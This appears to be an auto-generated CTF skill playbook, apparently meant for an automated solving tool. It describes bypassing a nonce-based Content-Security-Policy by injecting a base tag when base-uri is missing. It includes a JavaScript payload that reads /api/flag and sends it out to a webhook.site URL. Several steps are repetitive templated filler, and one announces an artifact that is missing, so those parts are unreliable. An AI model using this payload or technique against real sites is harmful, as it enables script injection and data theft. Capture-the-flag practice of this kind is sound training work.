---
id: ctf-web-advanced-client-side-attacks-csp-nonce-bypass-via-base-tag-hijacking-bsidessf-2026
name: CTF Web - Advanced Client-Side Attacks - CSP Nonce Bypass via base Tag Hijacking (BSidesSF 2026)
description: (web-tutorial-2): CSP uses script-src 'nonce-xxx' to restrict script execution to nonced scripts. However, the CSP is missing the base-uri directive. If you can inject HTML before a nonced script that loads from a relative URL, inject a tag to redirect the relative URL to your server.
category: web
triggers: [csp nonce bypass via base tag hijacking bsidessf 2026, xss, web_exploitation, ctf, web, advanced, client-side, attacks, csp, nonce]
tools: [python]
artifacts: []
requires: [target]
auto: false
trusted: false
priority: 50
network: true
validation: tested
source_playbook: ljagiello-ctf-skills-ctf-web-advanced-client-side-attacks-csp-nonce-bypass-via-b
version: 1.0.0
level: advanced
depends_on: [web-category-overview]
references: [skill:web-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: tested
---
# CTF Web - Advanced Client-Side Attacks - CSP Nonce Bypass via base Tag Hijacking (BSidesSF 2026)

> Converted from a technique playbook. **Draft:** review the commands and
> replace challenge-specific values before setting `auto: true` and
> `trusted: true`.

**Source:** `ljagiello-ctf-skills-ctf-web-advanced-client-side-attacks-csp-nonce-bypass-via-base-tag-hijacking-bsidessf-2-be19593.json` (`TECH-DFE00CF8377BE951`)
**Source validation:** `tested`

## When to use

- CSP Nonce Bypass via base Tag Hijacking (BSidesSF 2026)
- xss
- web_exploitation

## Steps

### 1. Recognize CSP Nonce Bypass via base Tag Hijacking (BSidesSF 2026)

(web-tutorial-2): CSP uses script-src 'nonce-xxx' to restrict script execution to nonced scripts. However, the CSP is missing the base-uri directive. If you can inject HTML before a nonced script that loads from a relative URL, inject a tag to redirect the relative URL to your server.

### 2. CSP Nonce Bypass via base Tag Hijacking (BSidesSF 2026)

Apply the documented csp nonce bypass via base tag hijacking (bsidessf 2026) technique with challenge-specific parameters and inspect the result.

**Expected:** Content-Security-Policy: script-src 'nonce-abc123'; default-src 'self'

### 3. CSP Nonce Bypass via base Tag Hijacking (BSidesSF 2026) (implementation 2)

Apply the documented csp nonce bypass via base tag hijacking (bsidessf 2026) technique with challenge-specific parameters and inspect the result. Documented artifact:

### 4. CSP Nonce Bypass via base Tag Hijacking (BSidesSF 2026) (implementation 3)

Apply the documented csp nonce bypass via base tag hijacking (bsidessf 2026) technique with challenge-specific parameters and inspect the result.

```python
# Host malicious test.js on attacker server
# test.js content:
"""
fetch('/api/flag')
  .then(r => r.text())
  .then(f => fetch('https://webhook.site/YOUR_ID?flag=' + encodeURIComponent(f)));
"""
```

## Placeholders to review

`YOUR_ID`

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
